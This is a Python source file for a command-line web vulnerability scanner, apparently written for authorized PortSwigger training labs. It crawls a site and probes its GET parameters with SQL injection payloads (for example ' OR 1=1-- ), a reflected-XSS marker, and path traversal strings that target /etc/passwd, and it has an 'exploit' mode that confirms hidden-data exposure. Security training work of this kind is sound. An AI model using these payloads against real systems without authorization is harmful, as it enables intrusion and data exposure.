

import argparse
import re
import sys
import time
from collections import deque
from datetime import datetime
from urllib.parse import (
    urljoin,
    urlparse,
    parse_qsl,
    urlencode,
    urlunparse,
)

import requests
from bs4 import BeautifulSoup
from rich.console import Console
from rich.panel import Panel
from rich.table import Table


# ============================================================
# CONFIGURATION
# ============================================================

console = Console()

TIMEOUT = 15
DELAY = 0.4

MAX_PAGES = 30
MAX_DEPTH = 2

USER_AGENT = (
    "Educational-PortSwigger-SQLi-Scanner/2.0 "
    "(Authorized Security Training)"
)

HEADERS = {
    "User-Agent": USER_AGENT,
    "Accept": (
        "text/html,application/xhtml+xml,"
        "application/xml;q=0.9,*/*;q=0.8"
    ),
}

results = []


# ============================================================
# HTTP SESSION
# ============================================================

session = requests.Session()
session.headers.update(HEADERS)


def request_url(
    url,
    method="GET",
    params=None,
    data=None
):
    try:

        response = session.request(
            method=method,
            url=url,
            params=params,
            data=data,
            timeout=TIMEOUT,
            allow_redirects=True
        )

        time.sleep(DELAY)

        return response

    except requests.RequestException as e:

        console.print(
            f"[red][!] Request error:[/red] {e}"
        )

        return None


# ============================================================
# URL HELPERS
# ============================================================

def normalize_url(url):

    parsed = urlparse(url)

    clean_path = parsed.path or "/"

    return urlunparse(
        (
            parsed.scheme,
            parsed.netloc,
            clean_path,
            "",
            parsed.query,
            ""
        )
    )


def same_origin(base_url, target_url):

    a = urlparse(base_url)
    b = urlparse(target_url)

    return (
        a.scheme == b.scheme
        and a.netloc == b.netloc
    )


def get_parameters(url):

    parsed = urlparse(url)

    return dict(
        parse_qsl(
            parsed.query,
            keep_blank_values=True
        )
    )


def replace_parameter(
    url,
    parameter,
    value
):

    parsed = urlparse(url)

    query = parse_qsl(
        parsed.query,
        keep_blank_values=True
    )

    new_query = []

    found = False

    for key, old_value in query:

        if key == parameter:

            new_query.append(
                (key, value)
            )

            found = True

        else:

            new_query.append(
                (key, old_value)
            )

    if not found:

        new_query.append(
            (parameter, value)
        )

    return urlunparse(
        parsed._replace(
            query=urlencode(
                new_query
            )
        )
    )


# ============================================================
# CRAWLER
# ============================================================

def extract_links(
    base_url,
    response
):

    links = set()

    try:

        soup = BeautifulSoup(
            response.text,
            "html.parser"
        )

    except Exception:

        return links

    for tag in soup.find_all(
        "a",
        href=True
    ):

        href = tag.get("href")

        if not href:
            continue

        if href.startswith(
            (
                "javascript:",
                "mailto:",
                "tel:"
            )
        ):
            continue

        absolute = urljoin(
            response.url,
            href
        )

        absolute = normalize_url(
            absolute
        )

        if same_origin(
            base_url,
            absolute
        ):

            links.add(
                absolute
            )

    return links


def crawl(
    start_url
):

    console.print(
        "\n[bold cyan][+] Crawling application...[/bold cyan]"
    )

    queue = deque()

    queue.append(
        (
            start_url,
            0
        )
    )

    visited = set()

    discovered = set()

    while queue and len(
        visited
    ) < MAX_PAGES:

        current, depth = queue.popleft()

        current = normalize_url(
            current
        )

        if current in visited:
            continue

        if depth > MAX_DEPTH:
            continue

        visited.add(
            current
        )

        console.print(
            f"    [dim]GET {current}[/dim]"
        )

        response = request_url(
            current
        )

        if not response:
            continue

        discovered.add(
            current
        )

        links = extract_links(
            start_url,
            response
        )

        for link in links:

            if link not in visited:

                discovered.add(
                    link
                )

                queue.append(
                    (
                        link,
                        depth + 1
                    )
                )

    console.print(
        f"[green][+] Pages discovered: "
        f"{len(discovered)}[/green]"
    )

    return discovered


# ============================================================
# PARAMETER DISCOVERY
# ============================================================

def discover_targets(
    urls
):

    targets = []

    for url in urls:

        parameters = get_parameters(
            url
        )

        if parameters:

            targets.append(
                (
                    url,
                    list(
                        parameters.keys()
                    )
                )
            )

    return targets


# ============================================================
# RESPONSE ANALYSIS
# ============================================================

def response_signature(
    response
):

    if not response:

        return None

    text = response.text

    return {
        "status": response.status_code,
        "length": len(text),
        "words": len(
            re.findall(
                r"\b\w+\b",
                text
            )
        ),
        "products": len(
            re.findall(
                r"(product|price|shop|category)",
                text,
                re.I
            )
        ),
    }


def similarity(
    a,
    b
):

    if not a or not b:

        return 0

    length_a = a["length"]
    length_b = b["length"]

    maximum = max(
        length_a,
        length_b,
        1
    )

    difference = abs(
        length_a - length_b
    )

    return 1 - (
        difference / maximum
    )


# ============================================================
# SQL ERROR DETECTION
# ============================================================

SQL_ERRORS = [

    r"sql syntax",
    r"mysql",
    r"mysqli",
    r"postgresql",
    r"postgres",
    r"oracle",
    r"ora-\d+",
    r"sqlite",
    r"sqlite3",
    r"microsoft sql server",
    r"odbc",
    r"syntax error",
    r"unclosed quotation",
    r"database error",
    r"unterminated",
    r"sqlstate",
]


def has_sql_error(
    text
):

    text = text.lower()

    for pattern in SQL_ERRORS:

        if re.search(
            pattern,
            text
        ):

            return True

    return False


# ============================================================
# RESULT HANDLING
# ============================================================

def add_result(
    vulnerability,
    severity,
    url,
    parameter,
    evidence,
    confidence
):

    results.append(
        {
            "timestamp":
                datetime.now().isoformat(),

            "vulnerability":
                vulnerability,

            "severity":
                severity,

            "url":
                url,

            "parameter":
                parameter,

            "evidence":
                evidence,

            "confidence":
                confidence
        }
    )


def print_finding(
    vulnerability,
    severity,
    parameter,
    evidence
):

    colors = {
        "CRITICAL": "bold red",
        "HIGH": "bold orange3",
        "MEDIUM": "bold yellow",
        "LOW": "bold blue",
        "SAFE": "bold green"
    }

    color = colors.get(
        severity,
        "white"
    )

    console.print()

    console.print(
        f"[{color}]■ {severity}[/{color}] "
        f"{vulnerability}"
    )

    console.print(
        f"    [bold]Parameter:[/bold] "
        f"{parameter}"
    )

    console.print(
        f"    [bold]Evidence:[/bold] "
        f"{evidence}"
    )


# ============================================================
# SQL INJECTION ENGINE
# ============================================================

def scan_sqli(
    url,
    parameter
):

    console.print(
        f"\n[cyan][+] Testing SQL Injection:[/cyan] "
        f"{parameter}"
    )

    baseline = request_url(
        url
    )

    if not baseline:

        return False

    baseline_sig = response_signature(
        baseline
    )

    # --------------------------------------------------------
    # 1. Syntax probe
    # --------------------------------------------------------

    syntax_payloads = [
        "'",
        "\"",
        "' ",
    ]

    for payload in syntax_payloads:

        test_url = replace_parameter(
            url,
            parameter,
            payload
        )

        response = request_url(
            test_url
        )

        if not response:
            continue

        if has_sql_error(
            response.text
        ):

            evidence = (
                "SQL/database error observed "
                f"after modifying '{parameter}'. "
                f"HTTP {response.status_code}."
            )

            add_result(
                "SQL Injection",
                "CRITICAL",
                test_url,
                parameter,
                evidence,
                "HIGH"
            )

            print_finding(
                "SQL Injection",
                "CRITICAL",
                parameter,
                evidence
            )

            return True

    # --------------------------------------------------------
    # 2. Boolean TRUE / FALSE testing
    # --------------------------------------------------------

    boolean_tests = [

        (
            "' OR 1=1-- ",
            "' OR 1=2-- "
        ),

        (
            "' OR '1'='1'-- ",
            "' OR '1'='2'-- "
        ),

        (
            "' OR 1=1#",
            "' OR 1=2#"
        ),

        (
            "' OR 'a'='a'-- ",
            "' OR 'a'='b'-- "
        ),
    ]

    for true_payload, false_payload in boolean_tests:

        true_url = replace_parameter(
            url,
            parameter,
            true_payload
        )

        false_url = replace_parameter(
            url,
            parameter,
            false_payload
        )

        true_response = request_url(
            true_url
        )

        false_response = request_url(
            false_url
        )

        if not true_response:
            continue

        if not false_response:
            continue

        true_sig = response_signature(
            true_response
        )

        false_sig = response_signature(
            false_response
        )

        true_similarity = similarity(
            baseline_sig,
            true_sig
        )

        false_similarity = similarity(
            baseline_sig,
            false_sig
        )

        true_false_difference = abs(
            true_sig["length"]
            -
            false_sig["length"]
        )

        # A strong TRUE/FALSE response difference
        # is evidence of conditional SQL behavior.

        if (
            true_false_difference > 100
            and
            true_similarity > 0.40
        ):

            evidence = (
                "TRUE/FALSE SQL conditions produced "
                "different application responses. "
                f"TRUE length={true_sig['length']}, "
                f"FALSE length={false_sig['length']}."
            )

            add_result(
                "SQL Injection",
                "CRITICAL",
                true_url,
                parameter,
                evidence,
                "HIGH"
            )

            print_finding(
                "SQL Injection",
                "CRITICAL",
                parameter,
                evidence
            )

            return True

    # --------------------------------------------------------
    # 3. PortSwigger WHERE-clause validation
    # --------------------------------------------------------

    # This is particularly useful for the
    # "retrieve hidden data" SQLi lab.
    #
    # PortSwigger documents the category parameter
    # and the always-true condition for this lab.

    if parameter.lower() in (
        "category",
        "cat"
    ):

        payload = "' OR 1=1-- "

        test_url = replace_parameter(
            url,
            parameter,
            payload
        )

        response = request_url(
            test_url
        )

        if response:

            test_sig = response_signature(
                response
            )

            difference = abs(
                test_sig["length"]
                -
                baseline_sig["length"]
            )

            if difference > 100:

                evidence = (
                    "PortSwigger-style WHERE-clause "
                    "SQL injection changed the result set. "
                    f"Baseline={baseline_sig['length']} bytes; "
                    f"Injected={test_sig['length']} bytes."
                )

                add_result(
                    "SQL Injection",
                    "CRITICAL",
                    test_url,
                    parameter,
                    evidence,
                    "HIGH"
                )

                print_finding(
                    "SQL Injection",
                    "CRITICAL",
                    parameter,
                    evidence
                )

                return True

    console.print(
        "    [green]No confirmed SQLi found.[/green]"
    )

    return False


# ============================================================
# PORTSWIGGER HIDDEN-DATA VALIDATION
# ============================================================

def validate_hidden_data(
    url,
    parameter
):

    console.print(
        "\n[bold cyan]"
        "[+] Attempting authorized lab validation..."
        "[/bold cyan]"
    )

    payloads = [

        "' OR 1=1-- ",

        "' OR '1'='1'-- ",

        "' OR 1=1#",

    ]

    baseline = request_url(
        url
    )

    if not baseline:
        return False

    baseline_text = baseline.text

    for payload in payloads:

        test_url = replace_parameter(
            url,
            parameter,
            payload
        )

        response = request_url(
            test_url
        )

        if not response:
            continue

        if len(response.text) > len(
            baseline_text
        ) + 100:

            evidence = (
                "Injected TRUE condition returned "
                "additional response content."
            )

            add_result(
                "SQL Injection - Hidden Data Exposure",
                "CRITICAL",
                test_url,
                parameter,
                evidence,
                "HIGH"
            )

            print_finding(
                "SQL Injection - Hidden Data Exposure",
                "CRITICAL",
                parameter,
                evidence
            )

            console.print(
                "\n[bold green]"
                "[+] Additional data appears to be exposed."
                "[/bold green]"
            )

            console.print(
                f"[dim]Validation URL:[/dim]\n"
                f"{test_url}"
            )

            return True

    console.print(
        "[yellow]No hidden-data response difference "
        "was confirmed.[/yellow]"
    )

    return False


# ============================================================
# XSS
# ============================================================

def scan_xss(
    url,
    parameter
):

    console.print(
        f"\n[cyan][+] Testing XSS:[/cyan] "
        f"{parameter}"
    )

    marker = "XSSSCANNER_92741"

    payload = (
        f"<xss-test>{marker}</xss-test>"
    )

    test_url = replace_parameter(
        url,
        parameter,
        payload
    )

    response = request_url(
        test_url
    )

    if not response:
        return

    if marker in response.text:

        evidence = (
            "Controlled marker was reflected "
            "in the HTTP response."
        )

        add_result(
            "Potential Reflected XSS",
            "HIGH",
            test_url,
            parameter,
            evidence,
            "MEDIUM"
        )

        print_finding(
            "Potential Reflected XSS",
            "HIGH",
            parameter,
            evidence
        )

    else:

        console.print(
            "    [green]No reflection detected.[/green]"
        )


# ============================================================
# PATH TRAVERSAL
# ============================================================

def scan_traversal(
    url,
    parameter
):

    console.print(
        f"\n[cyan][+] Testing Path Traversal:[/cyan] "
        f"{parameter}"
    )

    payloads = [

        "../../etc/passwd",

        "..%2f..%2f..%2fetc%2fpasswd",

        "..%252f..%252f..%252fetc%252fpasswd",

    ]

    indicators = [
        "root:x:0:0",
        "daemon:x:1:1",
        "[extensions]",
        "[boot loader]",
        "windows\\system32",
    ]

    for payload in payloads:

        test_url = replace_parameter(
            url,
            parameter,
            payload
        )

        response = request_url(
            test_url
        )

        if not response:
            continue

        body = response.text.lower()

        for indicator in indicators:

            if indicator.lower() in body:

                evidence = (
                    "Traversal probe returned "
                    f"known file-content indicator: "
                    f"{indicator}"
                )

                add_result(
                    "Path Traversal",
                    "HIGH",
                    test_url,
                    parameter,
                    evidence,
                    "HIGH"
                )

                print_finding(
                    "Path Traversal",
                    "HIGH",
                    parameter,
                    evidence
                )

                return

    console.print(
        "    [green]No traversal evidence detected.[/green]"
    )


# ============================================================
# MAIN SCAN
# ============================================================

def run_scan(
    target,
    scan_type,
    exploit_mode=False
):

    global results

    results = []

    console.print(
        Panel.fit(
            """
╔══════════════════════════════════════════════════╗
║        WEB VULNERABILITY SCANNER v2.0            ║
║                                                  ║
║     SQLi | XSS | Path Traversal                 ║
║     PortSwigger Training Support                 ║
╚══════════════════════════════════════════════════╝
            """,
            border_style="cyan"
        )
    )

    console.print(
        f"[bold]Target:[/bold] {target}"
    )

    # --------------------------------------------------------
    # Connectivity
    # --------------------------------------------------------

    console.print(
        "\n[cyan][+] Checking target...[/cyan]"
    )

    response = request_url(
        target
    )

    if not response:

        console.print(
            "[red][!] Unable to connect.[/red]"
        )

        return

    console.print(
        f"[green][+] HTTP {response.status_code}[/green]"
    )

    console.print(
        f"[green][+] Response: "
        f"{len(response.text)} bytes[/green]"
    )

    # --------------------------------------------------------
    # Crawl
    # --------------------------------------------------------

    pages = crawl(
        target
    )

    # Include starting page
    pages.add(
        normalize_url(target)
    )

    # --------------------------------------------------------
    # Discover parameters
    # --------------------------------------------------------

    targets = discover_targets(
        pages
    )

    console.print(
        f"\n[green][+] Parameterized endpoints: "
        f"{len(targets)}[/green]"
    )

    if not targets:

        console.print(
            "[yellow]No GET parameters discovered.[/yellow]"
        )

        console.print(
            "[yellow]"
            "The application may require a form/POST request "
            "or JavaScript-generated request."
            "[/yellow]"
        )

        return

    # --------------------------------------------------------
    # Print targets
    # --------------------------------------------------------

    table = Table(
        title="Discovered Parameters"
    )

    table.add_column(
        "Endpoint"
    )

    table.add_column(
        "Parameters"
    )

    for url, parameters in targets:

        table.add_row(
            url,
            ", ".join(parameters)
        )

    console.print(
        table
    )

    # --------------------------------------------------------
    # Scan
    # --------------------------------------------------------

    console.print(
        "\n[bold cyan]"
        "[+] Starting vulnerability analysis..."
        "[/bold cyan]"
    )

    for url, parameters in targets:

        for parameter in parameters:

            if scan_type in (
                "all",
                "sqli"
            ):

                vulnerable = scan_sqli(
                    url,
                    parameter
                )

                if (
                    vulnerable
                    and
                    exploit_mode
                ):

                    validate_hidden_data(
                        url,
                        parameter
                    )

            if scan_type in (
                "all",
                "xss"
            ):

                scan_xss(
                    url,
                    parameter
                )

            if scan_type in (
                "all",
                "traversal"
            ):

                scan_traversal(
                    url,
                    parameter
                )

    # --------------------------------------------------------
    # Summary
    # --------------------------------------------------------

    print_summary()

    write_report(
        target
    )


# ============================================================
# SUMMARY
# ============================================================

def print_summary():

    counts = {
        "CRITICAL": 0,
        "HIGH": 0,
        "MEDIUM": 0,
        "LOW": 0,
    }

    for result in results:

        severity = result[
            "severity"
        ]

        if severity in counts:

            counts[
                severity
            ] += 1

    table = Table(
        title="Scan Summary"
    )

    table.add_column(
        "Severity"
    )

    table.add_column(
        "Count",
        justify="center"
    )

    colors = {
        "CRITICAL": "red",
        "HIGH": "orange3",
        "MEDIUM": "yellow",
        "LOW": "blue",
    }

    for severity, count in counts.items():

        table.add_row(
            f"[{colors[severity]}]"
            f"{severity}"
            f"[/]",
            str(count)
        )

    console.print()
    console.print(
        table
    )

    console.print(
        f"\n[bold]Total findings: "
        f"{len(results)}[/bold]"
    )


# ============================================================
# REPORT
# ============================================================

def write_report(
    target
):

    filename = "scan_report.txt"

    with open(
        filename,
        "w",
        encoding="utf-8"
    ) as file:

        file.write(
            "WEB VULNERABILITY SCANNER REPORT\n"
        )

        file.write(
            "=" * 60
            + "\n\n"
        )

        file.write(
            f"Target: {target}\n"
        )

        file.write(
            f"Time: "
            f"{datetime.now().isoformat()}\n\n"
        )

        if not results:

            file.write(
                "No confirmed findings.\n"
            )

        for index, result in enumerate(
            results,
            1
        ):

            file.write(
                f"[{index}] "
                f"{result['severity']} - "
                f"{result['vulnerability']}\n"
            )

            file.write(
                f"URL: "
                f"{result['url']}\n"
            )

            file.write(
                f"Parameter: "
                f"{result['parameter']}\n"
            )

            file.write(
                f"Confidence: "
                f"{result['confidence']}\n"
            )

            file.write(
                f"Evidence: "
                f"{result['evidence']}\n"
            )

            file.write(
                "-" * 60
                + "\n"
            )

    console.print(
        f"\n[green][+] Report saved: "
        f"{filename}[/green]"
    )


# ============================================================
# CLI
# ============================================================

def main():

    parser = argparse.ArgumentParser(
        description=(
            "Educational web vulnerability scanner "
            "for authorized PortSwigger labs."
        )
    )

    parser.add_argument(
        "--url",
        required=True,
        help="Authorized target URL"
    )

    parser.add_argument(
        "--scan",
        choices=[
            "all",
            "sqli",
            "xss",
            "traversal"
        ],
        default="sqli",
        help="Scan type"
    )

    parser.add_argument(
        "--exploit",
        action="store_true",
        help=(
            "Validate SQLi response behavior "
            "against an authorized training lab."
        )
    )

    args = parser.parse_args()

    parsed = urlparse(
        args.url
    )

    if parsed.scheme not in (
        "http",
        "https"
    ):

        console.print(
            "[red]URL must begin with "
            "http:// or https://[/red]"
        )

        sys.exit(1)

    run_scan(
        args.url,
        args.scan,
        args.exploit
    )


if __name__ == "__main__":

    main()

